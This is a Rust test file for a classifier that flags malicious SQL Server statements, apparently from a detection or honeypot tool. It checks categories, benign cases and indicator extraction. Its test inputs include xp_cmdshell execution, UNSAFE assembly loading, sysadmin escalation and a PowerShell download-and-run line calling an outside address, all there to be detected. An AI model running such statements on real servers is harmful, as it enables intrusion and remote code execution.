//! The shipped heuristic table, statement by statement: every rule fires on a typical form,
//! benign statements raise nothing, and extraction returns raw command lines and indicators.

use rsh_proto_tds::sql::classify::{Category, ClassifierRules, Input, classify};
use rsh_proto_tds::{Category as C, Fact};

fn facts(sql: &str) -> Vec<Fact> {
    let rules = ClassifierRules::shipped().expect("shipped rules");
    classify(
        &rules,
        &Input {
            text: Some(sql),
            calls: Vec::new(),
        },
    )
}

fn categories(sql: &str) -> Vec<Category> {
    let mut c: Vec<Category> = facts(sql).into_iter().map(|f| f.category).collect();
    c.sort();
    c.dedup();
    c
}

#[test]
fn every_category_fires_on_a_typical_statement() {
    let table: &[(&str, C)] = &[
        ("SELECT @@VERSION", C::VersionQuery),
        ("select SERVERPROPERTY('ProductVersion')", C::VersionQuery),
        ("EXEC sp_configure", C::ConfigurationQuery),
        (
            "SELECT name, value FROM sys.configurations",
            C::ConfigurationQuery,
        ),
        ("SELECT name FROM sys.sql_logins", C::LoginEnumeration),
        ("SELECT SYSTEM_USER", C::LoginEnumeration),
        ("EXEC sp_who2", C::LoginEnumeration),
        ("SELECT IS_SRVROLEMEMBER('sysadmin')", C::RoleEnumeration),
        (
            "SELECT * FROM fn_my_permissions(NULL, 'SERVER')",
            C::RoleEnumeration,
        ),
        ("EXEC sp_linkedservers", C::LinkedServerEnumeration),
        (
            "SELECT srvname FROM master..sysservers",
            C::LinkedServerEnumeration,
        ),
        ("SELECT name FROM sys.databases", C::DatabaseEnumeration),
        (
            "SELECT * FROM INFORMATION_SCHEMA.TABLES",
            C::DatabaseEnumeration,
        ),
        (
            "EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE",
            C::CommandExecutionEnable,
        ),
        (
            "EXEC sp_configure 'Ole Automation Procedures', 1",
            C::CommandExecutionEnable,
        ),
        ("EXEC xp_cmdshell 'whoami'", C::CommandExecution),
        (
            "exec master.dbo.xp_cmdshell N'net user'",
            C::CommandExecution,
        ),
        (
            "EXEC sp_execute_external_script @language = N'Python', @script = N'import os'",
            C::CommandExecution,
        ),
        (
            "DECLARE @o INT; EXEC sp_OACreate 'WScript.Shell', @o OUT",
            C::AutomationProcedure,
        ),
        (
            "EXEC xp_dirtree '\\\\198.51.100.9\\share'",
            C::FileProcedure,
        ),
        ("EXEC master..xp_fileexist 'C:\\boot.ini'", C::FileProcedure),
        (
            "EXEC xp_regread 'HKEY_LOCAL_MACHINE', 'SOFTWARE\\X', 'Y'",
            C::RegistryProcedure,
        ),
        (
            "CREATE ASSEMBLY evil FROM 0x4D5A WITH PERMISSION_SET = UNSAFE",
            C::AssemblyLoading,
        ),
        (
            "EXEC sp_addextendedproc 'xp_evil', 'evil.dll'",
            C::ExtendedProcedureLoading,
        ),
        (
            "BULK INSERT t FROM '\\\\203.0.113.5\\x\\data.txt'",
            C::BulkOperation,
        ),
        (
            "EXEC msdb..sp_add_jobstep @job_name = 'j', @step_name = 's', @command = 'calc.exe'",
            C::JobCreation,
        ),
        (
            "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=192.0.2.1;Uid=sa;Pwd=x', 'select 1')",
            C::OutboundConnection,
        ),
        ("EXEC sp_addlinkedserver 'evil'", C::OutboundConnection),
        ("SELECT 'http://203.0.113.80/p.ps1'", C::OutboundConnection),
        ("EXECUTE AS LOGIN = 'sa'", C::Impersonation),
        (
            "EXEC sp_addsrvrolemember 'eve', 'sysadmin'",
            C::PrivilegeChange,
        ),
        (
            "ALTER SERVER ROLE sysadmin ADD MEMBER eve",
            C::PrivilegeChange,
        ),
        ("CREATE LOGIN eve WITH PASSWORD = 'P@ss'", C::AccountChange),
    ];
    for (sql, cat) in table {
        let got = categories(sql);
        assert!(got.contains(cat), "{sql:?}: expected {cat:?}, got {got:?}");
    }
}

#[test]
fn benign_statements_raise_nothing() {
    for sql in [
        "SET NOCOUNT ON",
        "SELECT 1",
        "SELECT id, total FROM dbo.Orders WHERE id = @id",
        "INSERT INTO dbo.Log (msg) VALUES ('ok')",
        "-- EXEC xp_cmdshell 'whoami'\nSELECT 1",
        "SELECT 'xp_cmdshell is just text here'",
    ] {
        assert_eq!(categories(sql), Vec::<Category>::new(), "{sql:?}");
    }
}

#[test]
fn command_lines_are_extracted_raw_and_never_interpreted() {
    let f = facts("EXEC xp_cmdshell 'powershell -nop -c \"iex(iwr http://203.0.113.80/a)\"'");
    let exec = f
        .iter()
        .find(|f| f.category == C::CommandExecution)
        .unwrap();
    assert_eq!(
        exec.command_lines,
        vec!["powershell -nop -c \"iex(iwr http://203.0.113.80/a)\"".to_owned()]
    );

    // Escaped quotes inside the literal are unescaped once, as the server would read them.
    let f = facts("EXEC xp_cmdshell 'echo ''hi'' > c:\\x.txt'");
    let exec = f
        .iter()
        .find(|f| f.category == C::CommandExecution)
        .unwrap();
    assert_eq!(exec.command_lines, vec!["echo 'hi' > c:\\x.txt".to_owned()]);

    // A variable argument: the command line is not knowable, but the call is still a fact.
    let f = facts("DECLARE @c VARCHAR(99) = 'whoami'; EXEC xp_cmdshell @c");
    assert!(f.iter().any(|f| f.category == C::CommandExecution));
}

#[test]
fn indicators_are_extracted() {
    let f = facts("EXEC xp_dirtree '\\\\198.51.100.9\\share\\x'");
    let unc: Vec<String> = f.iter().flat_map(|f| f.indicators.clone()).collect();
    assert!(
        unc.iter().any(|i| i.starts_with("\\\\198.51.100.9\\share")),
        "{unc:?}"
    );

    let f =
        facts("SELECT * FROM OPENROWSET('SQLNCLI', 'Server=192.0.2.1;Uid=sa;Pwd=x', 'select 1')");
    let ind: Vec<String> = f.iter().flat_map(|f| f.indicators.clone()).collect();
    assert!(
        ind.iter().any(|i| i.contains("Server=192.0.2.1")),
        "{ind:?}"
    );
}

#[test]
fn dynamic_sql_is_followed_to_the_configured_depth() {
    let got = categories("EXEC('EXEC xp_cmdshell ''whoami''')");
    assert!(got.contains(&C::CommandExecution), "{got:?}");
    let got = categories("EXEC sp_executesql N'EXEC xp_cmdshell ''whoami'''");
    assert!(got.contains(&C::CommandExecution), "{got:?}");
}

#[test]
fn the_shipped_table_is_marked_as_heuristics() {
    let text = include_str!("../descriptors/sql-heuristics.yaml");
    assert!(text.starts_with("# HEURISTICS"));
    let rules = ClassifierRules::shipped().unwrap();
    assert!(rules.note.to_lowercase().contains("not verified"));
    assert!(ClassifierRules::from_yaml("rules: [ { id: x, category: nope, any: [] } ]").is_err());
}
